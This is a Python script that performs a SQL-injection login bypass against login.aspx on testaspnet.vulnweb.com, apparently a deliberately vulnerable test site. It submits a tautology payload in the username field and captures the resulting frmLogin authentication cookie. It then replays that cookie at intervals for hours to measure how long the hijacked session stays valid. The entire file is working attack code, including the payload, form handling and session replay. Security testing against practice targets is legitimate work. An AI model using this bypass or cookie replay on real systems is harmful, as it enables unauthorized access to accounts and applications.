#!/usr/bin/env python3
"""Measure how long the frmLogin Forms-auth ticket issued by the login.aspx
SQL-injection bypass stays valid.

Runs the bypass once, then re-checks a set of pages with ONLY that cookie at a
fixed interval, appending one JSON line per check. Stops early when the ticket
stops being honoured, or after the configured deadline.

usage: ttl_frmlogin.py [interval_seconds] [max_hours] [outfile]
"""
import json
import re
import sys
import time

import requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

BASE = "http://testaspnet.vulnweb.com"
LOGIN = BASE + "/login.aspx"
PAYLOAD = "-1' OR 3*2*1=6 AND 000725=000725 -- "
PAGES = ["/default.aspx", "/ReadNews.aspx?id=1"]
ANON_MARK = re.compile(r"login\s+signup", re.I)
AUTH_MARK = re.compile(r"logout\s+admin|admin\s+post\s+news", re.I)
LOGIN_FORM = re.compile(r'name="tbUsername"', re.I)


def strip_tags(html):
    return re.sub(r"<[^>]+>", " ", html)


def form_fields(html):
    hidden, buttons = {}, []
    for m in re.finditer(r"<input\b[^>]*>", html, re.I):
        tag = m.group(0)
        n = re.search(r'name="([^"]*)"', tag, re.I)
        v = re.search(r'value="([^"]*)"', tag, re.I)
        t = re.search(r'type="([^"]*)"', tag, re.I)
        if not n:
            continue
        kind = (t.group(1) if t else "text").lower()
        if kind == "hidden":
            hidden[n.group(1)] = v.group(1) if v else ""
        elif kind == "submit":
            buttons.append((n.group(1), v.group(1) if v else "Login"))
    return hidden, buttons


def fingerprint(session, path):
    r = session.get(BASE + path, timeout=40)
    text = strip_tags(r.text)
    return {
        "bytes": len(r.content),
        "anon_ui": bool(ANON_MARK.search(text)),
        "auth_ui": bool(AUTH_MARK.search(text)),
        "login_form": bool(LOGIN_FORM.search(r.text)),
    }


def obtain_ticket():
    s = requests.Session()
    s.headers["User-Agent"] = "Mozilla/5.0 (ttl-probe/1.0)"
    page = s.get(LOGIN, timeout=40)
    hidden, buttons = form_fields(page.text)
    data = dict(hidden)
    data["tbUsername"] = PAYLOAD
    data["tbPassword"] = "wrong-password-on-purpose"
    for name, value in buttons:
        data[name] = value
    s.post(LOGIN, data=data, timeout=40, allow_redirects=True)
    return s.cookies.get("frmLogin")


def main():
    interval = int(sys.argv[1]) if len(sys.argv) > 1 else 300
    max_hours = float(sys.argv[2]) if len(sys.argv) > 2 else 12.0
    out = sys.argv[3] if len(sys.argv) > 3 else "/root/frmLogin-ttl.jsonl"

    ticket = None
    for attempt in range(1, 9):
        try:
            ticket = obtain_ticket()
        except Exception as exc:
            print("attempt %d error: %r" % (attempt, exc), flush=True)
            ticket = None
        if ticket:
            break
        print("attempt %d: no ticket, waiting 60s" % attempt, flush=True)
        time.sleep(60)
    started = time.time()
    if not ticket:
        record = {"event": "no_ticket", "ts": started,
                  "note": "tautology did not issue frmLogin after 8 attempts"}
        with open(out, "a") as fh:
            fh.write(json.dumps(record) + "\n")
        print(json.dumps(record))
        return 1

    with open(out, "a") as fh:
        fh.write(json.dumps({"event": "issued", "ts": started,
                             "ticket_len": len(ticket)}) + "\n")
    print("issued ticket of %d chars; interval=%ds deadline=%.1fh"
          % (len(ticket), interval, max_hours))

    deadline = started + max_hours * 3600
    alive = True
    while time.time() < deadline:
        time.sleep(interval)
        elapsed = int(time.time() - started)
        sess = requests.Session()
        sess.headers["User-Agent"] = "Mozilla/5.0 (ttl-probe/1.0)"
        sess.cookies.set("frmLogin", ticket)
        per_page = {}
        try:
            for path in PAGES:
                per_page[path] = fingerprint(sess, path)
        except Exception as exc:
            per_page["error"] = repr(exc)
        auth_pages = [p for p, v in per_page.items()
                      if isinstance(v, dict) and v.get("auth_ui")]
        alive = len(auth_pages) == len(PAGES)
        record = {"event": "check", "ts": time.time(), "elapsed_s": elapsed,
                  "elapsed_min": round(elapsed / 60.0, 1),
                  "pages": per_page, "auth_pages": len(auth_pages),
                  "alive": alive}
        with open(out, "a") as fh:
            fh.write(json.dumps(record) + "\n")
        print("t+%dmin alive=%s auth_pages=%d/%d"
              % (elapsed // 60, alive, len(auth_pages), len(PAGES)))
        if not alive:
            break

    with open(out, "a") as fh:
        fh.write(json.dumps({"event": "final", "ts": time.time(),
                             "elapsed_min": round((time.time() - started) / 60.0, 1),
                             "alive_at_end": alive}) + "\n")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
